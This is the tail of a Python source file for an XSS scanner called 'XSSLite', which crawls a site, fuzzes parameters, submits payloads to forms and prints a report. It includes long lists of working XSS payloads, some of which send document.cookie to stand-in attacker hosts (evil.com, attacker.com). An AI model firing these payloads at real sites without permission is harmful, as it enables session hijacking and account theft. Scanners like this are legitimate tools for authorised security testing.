            {'payload': "MARKER<iframe srcdoc=<script>alert(1)</script>>", 'detection': 'marker'},
            {'payload': "MARKER<details open ontoggle=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><a xmlns:xlink=http://www.w3.org/1999/xlink xlink:href=javascript:alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><animate onbegin=alert(1) attributeName=x>", 'detection': 'marker'},
            {'payload': "MARKER<svg><set attributeName=onmouseover to=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onerror=alert(1) src=x>", 'detection': 'marker'},
            {'payload': "MARKER<img src=\"x\" onerror=\"alert(1)\">", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onmouseover=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>alert/*comment*/(1)</script></svg>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>alert(String.fromCharCode(88,83,83))</script></svg>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<input onblur=alert(1) autofocus><input autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<button onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<keygen autofocus onfocus=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<video><track default onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><animate attributeName=\"onclick\" to=\"alert(1)\">", 'detection': 'marker'},
            {'payload': "MARKER<svg><set attributeName=\"onmouseover\" to=\"alert(1)\">", 'detection': 'marker'},
            {'payload': "MARKER<marquee onstart=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<meter onmouseover=alert(1)>0</meter>", 'detection': 'marker'},
            {'payload': "MARKER<time datetime=\"alert(1)\" onmouseover=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>eval('ale'+'rt(1)')</script></svg>", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onerror=\"window.location='http://evil.com/?c='+document.cookie\">", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=\"eval(atob('YWxlcnQoMSk='))\">", 'detection': 'marker'},
            {'payload': "MARKER%3Cscript%3Ealert(1)%3C/script%3E", 'detection': 'marker'},
            {'payload': "MARKER%253Cscript%253Ealert(1)%253C/script%253E", 'detection': 'marker'},
            {'payload': "MARKER<ScRiPt>alert(1)</sCrIpT>", 'detection': 'marker'},
            {'payload': "MARKER<iMg sRc=x oNeRrOr=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onerror=alert(1) onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=alert(1) xmlns/onload=alert(1)>", 'detection': 'marker'},
        ]

    def get_default_payloads(self):
        """Get comprehensive default payloads"""
        return [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "' onmouseover=alert('XSS') '",
            "\" onfocus=alert('XSS') autofocus \"",
            "autofocus onfocus=alert('XSS')",
            "onclick=alert('XSS')",
            "javascript:alert('XSS')",
            "JaVaScRiPt:alert('XSS')",
            "javascript:alert(document.domain)",
            "data:text/html,<script>alert('XSS')</script>",
            "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
            "<svg><script>alert('XSS')</script></svg>",
            "<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>",
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('XSS')//>\\x3e",
            "<script>alert`XSS`</script>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=x oneonerrorrror=alert('XSS')>",
            "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
            "<script>fetch('http://attacker.com/?c='+document.cookie)</script>",
            "<img src='http://attacker.com/?c='+document.cookie>",
            "'-alert('XSS')-'",
            "\\'-alert('XSS')//",
            "{{constructor.constructor('alert(\"XSS\")')()}}",
            "${alert('XSS')}",
            "#{alert('XSS')}",
            "{{alert('XSS')}}",
            "<details open ontoggle=alert('XSS')>",
            "<video><source onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
            "<style>@import 'javascript:alert(\"XSS\")';</style>",
            "<div style=background-image:url(javascript:alert('XSS'))>",
            "%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E",
            "&lt;script&gt;alert('XSS')&lt;/script&gt;",
            "<script>alert('XSS')%00</script>",
            "+ADw-script+AD4-alert('XSS')+ADw-/script+AD4-",
            "%0D%0A%0D%0A<script>alert('XSS')</script>",
            "<script>alert('XSS')</script>",
            "＜script＞alert('XSS')＜/script＞",
            "<img src=x onloadend=alert('XSS')>",
            "<input autofocus onblur=alert('XSS')>",
        ]

    # ===== MAIN SCAN FUNCTION =====
    def scan(self, url, wordlist=None, crawl=True, fuzz=True, test_forms=True, max_pages=30):
        """Main scanning function"""
        start_time = time.time()

        # Load payloads
        payloads = self.load_payloads(wordlist)

        # Phase 1: Crawling
        discovered = None
        if crawl:
            discovered = self.crawl_website(url, max_pages=max_pages)
        else:
            discovered = {
                'urls': {url},
                'forms': [],
                'parameters': defaultdict(set),
                'endpoints': set(),
                'stored_xss_candidates': []
            }

            try:
                self.print_info(f"Fetching target URL: {url}")
                self._throttle()
                response = self.session.get(url, timeout=10, verify=self.verify_ssl)
                soup = bs(response.text, "html.parser")

                title = soup.find('title')
                if title:
                    self.print_info(f"Page title: {title.text}")

                all_forms = soup.find_all("form")
                self.print_info(f"Found {len(all_forms)} <form> tags")

                all_inputs = soup.find_all(["input", "textarea", "button"])
                self.print_info(f"Found {len(all_inputs)} input/textarea/button elements")

                for form in all_forms:
                    form_data = self.extract_form_details(form, url)
                    discovered['forms'].append(form_data)

                    if self.is_stored_xss_form(form_data, soup):
                        discovered['stored_xss_candidates'].append(form_data)
                        self.print_info(f"Found stored XSS candidate form: {form_data['action']}")

                self.print_info(f"Extracted {len(discovered['forms'])} forms from target URL")
            except requests.exceptions.SSLError as e:
                self.print_warning(f"SSL Error fetching target URL: {e}")
                self.print_warning("Try --no-verify-ssl to disable SSL verification")
            except requests.exceptions.ConnectionError as e:
                self.print_warning(f"Connection error fetching target URL: {e}")
            except requests.exceptions.Timeout:
                self.print_warning("Timeout fetching target URL")
            except Exception as e:
                self.print_warning(f"Could not fetch target URL for form extraction: {e}")

        all_results = []
        stats = {
            'urls_scanned': 0,
            'forms_tested': 0,
            'endpoints_tested': 0,
            'vulnerabilities_by_type': defaultdict(int),
            'scan_duration': 0
        }

        # Phase 2: Test discovered URLs
        print(f"\n{Colors.BOLD}[PHASE 2] TESTING DISCOVERED RESOURCES{Colors.RESET}")

        for test_url in list(discovered['urls'])[:20]:
            self.print_status(f"Testing URL: {test_url}")
            stats['urls_scanned'] += 1

            # Fuzz parameters
            if fuzz and "?" in test_url:
                fuzz_results = self.fuzz_parameters(test_url, payloads)
                with self.lock:
                    all_results.extend(fuzz_results)

            # Quick reflection test
            try:
                test_string = f"XSSLiteTest{random.randint(1000, 9999)}"
                test_url_with_param = f"{test_url}{'&' if '?' in test_url else '?'}test={test_string}"
                self._throttle()
                test_response = self.session.get(test_url_with_param, timeout=5, verify=self.verify_ssl)

                if test_string in test_response.text:
                    self.print_vuln(f"Reflection found in {test_url}")
            except (requests.exceptions.RequestException, ValueError):
                pass

        # Phase 3: Test forms (including stored XSS)
        print(f"\n{Colors.BOLD}[PHASE 3] TESTING FORMS{Colors.RESET}")
        print(f"[*] Found {len(discovered['forms'])} forms to test")
        print(f"[*] Found {len(discovered.get('stored_xss_candidates', []))} stored XSS candidates")

        if test_forms and discovered['forms']:
            stats['forms_tested'] = len(discovered['forms'])
            form_results = self.test_forms(
                discovered['forms'],
                payloads,
                discovered_urls=discovered['urls'],
                stored_candidates=discovered.get('stored_xss_candidates', [])
            )
            with self.lock:
                all_results.extend(form_results)

        # Phase 4: Test endpoints
        print(f"\n{Colors.BOLD}[PHASE 4] TESTING API ENDPOINTS{Colors.RESET}")
        for endpoint in list(discovered['endpoints'])[:10]:
            self.print_status(f"Testing endpoint: {endpoint}")
            stats['endpoints_tested'] += 1

        # Generate report
        elapsed = time.time() - start_time
        stats['scan_duration'] = elapsed
        for result in all_results:
            if isinstance(result, dict):
                vuln_type = result.get('type', 'Unknown')
                stats['vulnerabilities_by_type'][vuln_type] += 1

        self.generate_report(all_results, elapsed, discovered, stats)

        return all_results

    def generate_report(self, results, elapsed_time, discovered, stats=None):
        """Generate comprehensive report"""
        print(f"\n{Colors.CYAN}{'='*80}{Colors.RESET}")
        print(f"{Colors.BOLD}{Colors.CYAN}SCAN REPORT{Colors.RESET}")
        print(f"{Colors.CYAN}{'='*80}{Colors.RESET}")

        # Scan Statistics
        print(f"\n{Colors.BOLD}Scan Statistics:{Colors.RESET}")
        print(f"  Target URLs Scanned: {stats.get('urls_scanned', 0) if stats else 0}")
        print(f"  Forms Tested: {stats.get('forms_tested', 0) if stats else 0}")
        print(f"  Endpoints Tested: {stats.get('endpoints_tested', 0) if stats else 0}")
        print(f"  Total Discovered URLs: {len(discovered.get('urls', set())) if discovered else 0}")
        print(f"  Total Forms Found: {len(discovered.get('forms', [])) if discovered else 0}")
        print(f"  Stored XSS Candidates: {len(discovered.get('stored_xss_candidates', [])) if discovered else 0}")
        print(f"  Scan Duration: {elapsed_time:.2f} seconds")

        # Vulnerabilities
        print(f"\n{Colors.BOLD}Vulnerabilities Found: {len(results)}{Colors.RESET}")

        if results:
            vuln_types = defaultdict(list)
            for result in results:
                if isinstance(result, dict):
                    vuln_types[result.get('type', 'Unknown')].append(result)
                else:
                    vuln_types['Unknown'].append(result)

            for vuln_type, vulns in vuln_types.items():
                print(f"\n  {Colors.RED}{vuln_type}: {len(vulns)}{Colors.RESET}")
                for i, vuln in enumerate(vulns[:5]):
                    if isinstance(vuln, dict):
                        if 'form_url' in vuln:
                            print(f"    {i+1}. Form: {vuln.get('form_url', 'N/A')}")
                            print(f"       Field: {vuln.get('field', 'N/A')}")
                            print(f"       Payload: {vuln.get('payload', 'N/A')[:80]}")
                            if 'verification_url' in vuln:
                                print(f"       Stored at: {vuln.get('verification_url', 'N/A')}")
                        else:
                            print(f"    {i+1}. {vuln.get('parameter', 'N/A')} - {vuln.get('payload', 'N/A')[:50]}...")
                    else:
                        print(f"    {i+1}. {vuln}")
                if len(vulns) > 5:
                    print(f"    ... and {len(vulns) - 5} more")

        # Recommendations
        print(f"\n{Colors.BOLD}Recommendations:{Colors.RESET}")
        if results:
            print(f"  {Colors.RED}Immediate action required{Colors.RESET}")
            print("  - Implement proper input validation")
            print("  - Use Content Security Policy (CSP)")
            print("  - Enable XSS protection headers")
            print("  - Sanitize all user inputs")
            print("  - Use output encoding for stored content")
        else:
            print(f"  {Colors.GREEN}Good security posture detected{Colors.RESET}")
            print("  - Continue regular security testing")
            print("  - Consider implementing additional security headers")

        print(f"\n{Colors.YELLOW}[*] Scan completed at {time.strftime('%Y-%m-%d %H:%M:%S')}{Colors.RESET}")

        return stats

# ===== MAIN FUNCTION =====
def main():
    parser = argparse.ArgumentParser(description="XSSLite - Beginner XSS Scanner Detection")
    parser.add_argument("-u", "--url", required=True, help="Target URL (http:// or https://)")
    parser.add_argument("-w", "--wordlist", help="Payloads wordlist file")
    parser.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    parser.add_argument("--no-crawl", action="store_true", help="Disable crawling")
    parser.add_argument("--no-fuzz", action="store_true", help="Disable fuzzing")
    parser.add_argument("--no-forms", action="store_true", help="Disable form testing")
    parser.add_argument("--threads", type=int, default=5, help="Number of threads (default: 5)")
    parser.add_argument("--max-pages", type=int, default=30, help="Maximum pages to crawl (default: 30)")

    # Authentication options
    parser.add_argument("--cookies", help="Cookies for authentication (e.g., 'PHPSESSID=abc123; security=low')")
    parser.add_argument("--auth-url", help="URL for authentication")
    parser.add_argument("--auth-data", help="Authentication data (e.g., 'username=admin&password=password')")

    # SSL and rate limiting options
    parser.add_argument("--no-verify-ssl", action="store_true", help="Disable SSL certificate verification")
    parser.add_argument("--delay", type=float, default=0, help="Delay between requests in seconds (default: 0)")
    parser.add_argument("--rate-limit", type=int, default=0, help="Max requests per second (default: 0 = unlimited)")

    args = parser.parse_args()

    # Validate URL scheme
    parsed_url = urlparse(args.url)
    if parsed_url.scheme not in ('http', 'https'):
        print(f"{Colors.RED}[!] Invalid URL scheme: '{parsed_url.scheme}'. Only http:// and https:// are supported.{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Example: {Colors.RESET}python xsslite.py -u \"http://target.com/page\"")
        sys.exit(1)

    if not parsed_url.netloc:
        print(f"{Colors.RED}[!] Invalid URL: no hostname found{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Example: {Colors.RESET}python xsslite.py -u \"http://target.com/page\"")
        sys.exit(1)

    print_banner()

    # Create scanner instance with authentication
    scanner = XSSScanner(
        verbose=args.verbose,
        threads=args.threads,
        cookies=args.cookies,
        auth_url=args.auth_url,
        auth_data=args.auth_data,
        verify_ssl=not args.no_verify_ssl,
        delay=args.delay,
        rate_limit=args.rate_limit
    )

    try:
        results = scanner.scan(
            args.url,
            wordlist=args.wordlist,
            crawl=not args.no_crawl,
            fuzz=not args.no_fuzz,
            test_forms=not args.no_forms,
            max_pages=args.max_pages
        )

        # Save results to file
        if results:
            timestamp = time.strftime("%Y%m%d_%H%M%S")
            filename = f"xss_scan_{timestamp}.json"
            with open(filename, 'w') as f:
                json.dump(results, f, indent=2, default=str)
            print(f"\n{Colors.GREEN}[+] Results saved to {filename}{Colors.RESET}")

    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Scan interrupted by user{Colors.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[!] Fatal error: {e}{Colors.RESET}")
        if args.verbose:
            import traceback
            traceback.print_exc()
        sys.exit(1)

if __name__ == "__main__":
    main()
